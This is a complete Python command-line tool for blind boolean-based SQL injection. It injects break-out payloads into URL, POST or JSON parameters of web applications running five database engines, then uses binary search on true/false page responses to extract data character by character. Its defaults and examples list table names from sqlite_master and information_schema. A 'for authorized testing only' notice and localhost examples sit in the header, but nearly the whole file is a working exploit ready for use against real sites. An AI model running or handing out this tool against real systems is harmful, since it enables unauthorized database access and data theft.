#!/usr/bin/env python3
"""
Blind boolean-based SQLi, multi-engine and multi-lab. For authorized testing only.

Extracts text by binary search using a true/false oracle. Define the FALSE condition
with --false-mark (text shown when false) or the TRUE one with --true-mark.

Multi-lab: GET/POST (--method/--data with optional *), headers/cookie, Burp proxy, insecure TLS,
configurable break-out (--prefix / --op / --suffix) and per-engine functions (--engine).

Examples:
  python3 sqli_boolean.py --engine sqlite --url 'http://127.0.0.1:8080/search?sku=*' --false-mark 'Sin resultados'
  python3 sqli_boolean.py --engine mysql  --url 'http://host/item?id=1*' --prefix ' ' --true-mark 'Welcome' \
          --expr "(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())"
* marks the injection point; string -> --prefix ' , numeric -> --prefix ' '.
"""
import requests, re, sys, argparse, html, json
from urllib.parse import quote
try: requests.packages.urllib3.disable_warnings()
except Exception: pass

# per-engine functions: length, char code, substring
FN = {
    "sqlite":   {"len": "length", "ord": "unicode", "sub": "substr"},
    "mysql":    {"len": "length", "ord": "ascii",   "sub": "substr"},
    "postgres": {"len": "length", "ord": "ascii",   "sub": "substr"},
    "mssql":    {"len": "len",    "ord": "ascii",   "sub": "substring"},
    "oracle":   {"len": "length", "ord": "ascii",   "sub": "substr"},
}

def headers_from(args):
    h = {}
    for item in (args.header or []):
        if ":" in item:
            k, v = item.split(":", 1); h[k.strip()] = v.strip()
    if args.cookie: h["Cookie"] = args.cookie
    return h

def body_encode(data, payload):
    """URL-encode for form bodies; JSON-escape when the body is JSON."""
    if data.lstrip()[:1] in ("{", "["):
        return json.dumps(payload)[1:-1]
    return quote(payload, safe="")

def send(args, payload):
    url, data, params = args.url, args.data, None
    if "*" in url:
        url = url.replace("*", quote(payload, safe=""))
    elif data and "*" in data:
        data = data.replace("*", body_encode(data, payload))
    elif data:
        data = re.sub(r'((^|&)' + re.escape(args.param) + r'=)[^&]*',
                      lambda m: m.group(1) + quote(payload, safe=""), data)
    else:
        params = {args.param: payload}
    proxies = {"http": args.proxy, "https": args.proxy} if args.proxy else None
    r = requests.request(args.method, url, params=params,
                         data=(data if args.method.upper() != "GET" else None),
                         headers=headers_from(args), proxies=proxies,
                         verify=not args.insecure, timeout=args.timeout, allow_redirects=True)
    return html.unescape(r.text)

def is_true(args, cond):
    payload = " ".join(x for x in [args.prefix, args.op, "(" + cond + ")", args.suffix] if x).rstrip()
    body = send(args, payload)
    if args.true_mark is not None:
        return args.true_mark in body            # TRUE if the true-mark is present
    return args.false_mark not in body           # TRUE if the false-mark is absent

def value(args, expr, hi):                       # binary search for an integer
    lo = 0
    while lo < hi:
        mid = (lo + hi) // 2
        if is_true(args, f"{expr} <= {mid}"): hi = mid
        else:                                 lo = mid + 1
    return lo

def extract(args, sub):
    fn = FN[args.engine]
    n = value(args, f"{fn['len']}({sub})", 8192)
    out = ""
    for i in range(1, n + 1):
        c = chr(value(args, f"{fn['ord']}({fn['sub']}({sub},{i},1))", 0x110000))
        out += c; sys.stdout.write(c); sys.stdout.flush()
    print(); return out

if __name__ == "__main__":
    ap = argparse.ArgumentParser(
        prog="sqli_boolean.py",
        description="Blind boolean-based SQLi, multi-engine and multi-lab (binary search). Define the "
                    "oracle with --false-mark or --true-mark.",
        epilog="Examples:\n"
               "  python3 sqli_boolean.py --engine sqlite --url 'http://127.0.0.1:8080/search?sku=*' --false-mark 'Sin resultados'\n"
               "  python3 sqli_boolean.py --engine mysql  --url 'http://host/item?id=1*' --prefix ' ' --true-mark 'Welcome' \\\n"
               "          --expr \"(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())\"\n"
               "* in --url or --data = injection point (recommended). Without *, it injects in --param.",
        formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--engine", default="sqlite", choices=list(FN.keys()), help="engine (sets length/ord/substr)")
    ap.add_argument("--url", required=True, help="target URL (may contain * as the injection point)")
    ap.add_argument("--param", default="sku", help="parameter to inject when no * is present (default: sku)")
    ap.add_argument("--method", default="GET", help="GET or POST (default: GET)")
    ap.add_argument("--data", help="POST body (may contain *)")
    ap.add_argument("--header", action="append", help="header 'K: V' (repeatable)")
    ap.add_argument("--cookie", help="full Cookie header")
    ap.add_argument("--proxy", help="proxy, e.g. http://127.0.0.1:8080 (Burp)")
    ap.add_argument("--insecure", action="store_true", help="skip TLS verification")
    ap.add_argument("--timeout", type=int, default=15, help="per-request timeout (default: 15)")
    ap.add_argument("--prefix", default="'", help="break-out before the payload (default: ' for string; numeric: ' ')")
    ap.add_argument("--op", default="OR", help="operator: OR or AND (default: OR)")
    ap.add_argument("--suffix", default="-- -", help="closing comment (default: -- - ; or #)")
    ap.add_argument("--false-mark", default="Sin resultados", help="text present when the condition is FALSE")
    ap.add_argument("--true-mark", help="text present when TRUE (takes priority over --false-mark)")
    ap.add_argument("--expr", default="(SELECT group_concat(name) FROM sqlite_master WHERE type='table')",
                    help="text subquery to extract")
    args = ap.parse_args()
    extract(args, args.expr)
